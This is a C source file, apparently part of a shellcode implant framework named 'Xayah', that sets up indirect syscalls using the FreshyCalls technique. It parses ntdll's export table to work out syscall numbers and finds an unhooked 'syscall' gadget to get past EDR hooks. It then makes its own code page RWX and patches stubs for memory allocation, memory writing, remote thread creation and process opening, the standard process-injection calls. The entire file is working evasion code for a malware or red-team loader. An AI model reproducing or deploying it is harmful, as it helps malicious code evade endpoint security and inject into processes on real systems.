/*
 * Syscall.c: Indirect syscall initialisation (FreshyCalls)
 *
 * 1. Collect Nt* exports from ntdll EAT
 * 2. Sort by VA → SSN = sorted index
 * 3. Find an unhooked "syscall" gadget inside ntdll
 * 4. Locate our ASM stub block via GetRIP() scan (no SYMBOL())
 * 5. Make that page RWX via direct NtProtectVirtualMemory, patch, restore
 */

#include <Xayah.h>
#include <Syscall.h>
#include <Win32.h>
#include <Hashes.h>
#include <Memory.h>
#include <Debug.h>

extern PVOID SysGadget; /* exists in Syscall.asm: not used via SYMBOL */

typedef struct _NT_EXPORT_ENTRY {
    PVOID Addr;
    DWORD Hash;
} NT_EXPORT_ENTRY;

#define MAX_NT_EXPORTS  600
#define SYS_STUB_COUNT  8
#define SYS_STUB_STRIDE 19   /* bytes per SYS_STUB in Syscall.asm */
#define SYS_SSN_OFFSET  15   /* SSN dword offset within each stub */

static XAYAH VOID SortByAddr( NT_EXPORT_ENTRY *Arr, INT Count )
{
    for ( INT i = 1; i < Count; i++ ) {
        NT_EXPORT_ENTRY Key = Arr[ i ];
        INT j = i - 1;
        while ( j >= 0 && (ULONG_PTR)Arr[ j ].Addr > (ULONG_PTR)Key.Addr ) {
            Arr[ j + 1 ] = Arr[ j ];
            j--;
        }
        Arr[ j + 1 ] = Key;
    }
}

/*
 * Locate SysGadget by scanning backwards from GetRIP for:
 *   00 00 00 00 00 00 00 00  49 89 CA
 * (8-byte zero SysGadget slot + first stub prologue)
 */
static XAYAH PBYTE FindStubBlock( VOID )
{
    PBYTE Rip = (PBYTE)GetRIP();

    /* Stubs sit a few hundred bytes before GetRIP (.text$B then .text$F).
     * Keep the window small so we never read before the shellcode base. */
    for ( INT off = 0; off < 0x800; off++ ) {
        PBYTE p = Rip - off;
        if ( p[0] == 0x00 && p[1] == 0x00 && p[2] == 0x00 && p[3] == 0x00 &&
             p[4] == 0x00 && p[5] == 0x00 && p[6] == 0x00 && p[7] == 0x00 &&
             p[8] == 0x49 && p[9] == 0x89 && p[10] == 0xCA )
        {
            return p; /* points at SysGadget */
        }
    }
    return NULL;
}

XAYAH BOOL SyscallInit( VOID )
{
    NAMESPACE_XAYAH

    PVOID NtdllBase = Instance->Modules.Ntdll;
    if ( !NtdllBase ) return FALSE;

    XDBG( "SyscallInit: walk EAT" );

    PIMAGE_DOS_HEADER       Dos = (PIMAGE_DOS_HEADER)NtdllBase;
    PIMAGE_NT_HEADERS       Nt  = (PIMAGE_NT_HEADERS)( (PBYTE)NtdllBase + Dos->e_lfanew );
    DWORD                   ImgSize = Nt->OptionalHeader.SizeOfImage;
    PIMAGE_EXPORT_DIRECTORY Exp = (PIMAGE_EXPORT_DIRECTORY)(
                                    (PBYTE)NtdllBase +
                                    Nt->OptionalHeader.DataDirectory[ IMAGE_DIRECTORY_ENTRY_EXPORT ].VirtualAddress );

    PDWORD Names     = (PDWORD)( (PBYTE)NtdllBase + Exp->AddressOfNames );
    PDWORD Functions = (PDWORD)( (PBYTE)NtdllBase + Exp->AddressOfFunctions );
    PWORD  Ordinals  = (PWORD )( (PBYTE)NtdllBase + Exp->AddressOfNameOrdinals );

    NT_EXPORT_ENTRY *Entries =
        (NT_EXPORT_ENTRY *)NtHeapAlloc( MAX_NT_EXPORTS * sizeof(NT_EXPORT_ENTRY) );
    if ( !Entries ) {
        XDBG( "SyscallInit: Entries alloc FAILED" );
        return FALSE;
    }

    INT Count = 0;
    for ( DWORD i = 0; i < Exp->NumberOfNames && Count < MAX_NT_EXPORTS; i++ ) {
        PCHAR Name = (PCHAR)( (PBYTE)NtdllBase + Names[ i ] );
        /* FreshyCalls: sort Zw* only — Nt* includes non-syscall helpers and shifts SSNs */
        if ( Name[0] != 'Z' || Name[1] != 'w' ) continue;

        DWORD Rva = Functions[ Ordinals[ i ] ];
        /* Skip forwarded exports (RVA inside export dir) */
        DWORD ExpRva  = Nt->OptionalHeader.DataDirectory[ IMAGE_DIRECTORY_ENTRY_EXPORT ].VirtualAddress;
        DWORD ExpSize = Nt->OptionalHeader.DataDirectory[ IMAGE_DIRECTORY_ENTRY_EXPORT ].Size;
        if ( Rva >= ExpRva && Rva < ExpRva + ExpSize ) continue;

        Entries[ Count ].Addr = (PVOID)( (PBYTE)NtdllBase + Rva );
        /* Hash as Nt* equivalent so TargetHashes (NtProtect...) still match */
        {
            CHAR NtName[ 128 ];
            INT  n = 0;
            NtName[ n++ ] = 'N';
            NtName[ n++ ] = 't';
            for ( INT k = 2; Name[ k ] && n < 126; k++ )
                NtName[ n++ ] = Name[ k ];
            NtName[ n ] = 0;
            Entries[ Count ].Hash = HashStringA( NtName, 0 );
        }
        Count++;
    }

    XDBG( "SyscallInit: sort" );
    SortByAddr( Entries, Count );

    /* ---- Find syscall gadget (bounds-checked against SizeOfImage) ---- */
    XDBG( "SyscallInit: find gadget" );
    PVOID Gadget = NULL;
    for ( INT i = 0; i < Count && !Gadget; i++ ) {
        PBYTE Fn = (PBYTE)Entries[ i ].Addr;

        /* Must have at least 64 readable bytes inside ntdll */
        if ( (ULONG_PTR)Fn < (ULONG_PTR)NtdllBase ) continue;
        if ( (ULONG_PTR)Fn + 64 > (ULONG_PTR)NtdllBase + ImgSize ) continue;

        /* Unhooked stub: mov r10, rcx = 4C 8B D1 */
        if ( Fn[0] != 0x4C || Fn[1] != 0x8B || Fn[2] != 0xD1 ) continue;

        for ( INT j = 0; j < 64; j++ ) {
            if ( Fn[ j ] == 0x0F && Fn[ j + 1 ] == 0x05 ) {
                Gadget = (PVOID)( Fn + j );
                break;
            }
        }
    }

    if ( !Gadget ) {
        XDBG( "SyscallInit: no gadget" );
        NtHeapFree( Entries );
        return FALSE;
    }
    XDBG( "SyscallInit: gadget OK" );

    /* ---- Locate our stub block (GetRIP scan: no SYMBOL) ---- */
    PBYTE StubBlock = FindStubBlock();
    if ( !StubBlock ) {
        XDBG( "SyscallInit: stub block not found" );
        NtHeapFree( Entries );
        return FALSE;
    }
    XDBG( "SyscallInit: stub block OK" );

    /* ---- Make page writable via direct ntdll NtProtectVirtualMemory ---- */
    FN_NtProtectVirtualMemory pNtProtect =
        (FN_NtProtectVirtualMemory)LdrFunction( NtdllBase, HASH_NTPROTECTVIRTUALMEM );
    if ( !pNtProtect ) {
        XDBG( "SyscallInit: NtProtect resolve FAILED" );
        NtHeapFree( Entries );
        return FALSE;
    }

    PVOID  ProtBase = (PVOID)( (ULONG_PTR)StubBlock & ~( (ULONG_PTR)0xFFF ) );
    SIZE_T ProtSize = 0x1000;
    ULONG  OldProt  = 0;

    NTSTATUS St = pNtProtect( NtCurrentProcess(), &ProtBase, &ProtSize,
                              PAGE_EXECUTE_READWRITE, &OldProt );
    if ( St < 0 ) {
        XDBG( "SyscallInit: NtProtect RWX FAILED" );
        NtHeapFree( Entries );
        return FALSE;
    }
    XDBG( "SyscallInit: page RWX" );

    /* ---- Patch SysGadget (first 8 bytes of stub block) ---- */
    *(PVOID *)StubBlock = Gadget;

    /* ---- Patch SSNs: stub order matches Syscall.asm ---- */
    DWORD TargetHashes[ SYS_STUB_COUNT ] = {
        HASH_NTPROTECTVIRTUALMEM,
        HASH_NTDELAYEXECUTION,
        HASH_NTALLOCATEVIRTUALMEMORY,
        HASH_NTFREEVIRTUALMEMORY,
        HASH_NTCREATETHREADEX,
        HASH_NTWRITEVIRTUALMEMORY,
        HASH_NTOPENPROCESS,
        HASH_NTCLOSE,
    };

    PBYTE StubStart = StubBlock + 8; /* after SysGadget dq */
    for ( INT t = 0; t < SYS_STUB_COUNT; t++ ) {
        DWORD *SsnSlot = (DWORD *)( StubStart + t * SYS_STUB_STRIDE + SYS_SSN_OFFSET );
        *SsnSlot = 0;
        for ( INT i = 0; i < Count; i++ ) {
            if ( Entries[ i ].Hash == TargetHashes[ t ] ) {
                *SsnSlot = (DWORD)i;
                break;
            }
        }
    }
    XDBG( "SyscallInit: stubs patched" );

    /* Restore protection */
    ProtBase = (PVOID)( (ULONG_PTR)StubBlock & ~( (ULONG_PTR)0xFFF ) );
    ProtSize = 0x1000;
    {
        ULONG Tmp = 0;
        pNtProtect( NtCurrentProcess(), &ProtBase, &ProtSize,
                    OldProt ? OldProt : PAGE_EXECUTE_READ, &Tmp );
    }

    NtHeapFree( Entries );
    XDBG( "SyscallInit: done" );
    return TRUE;
}
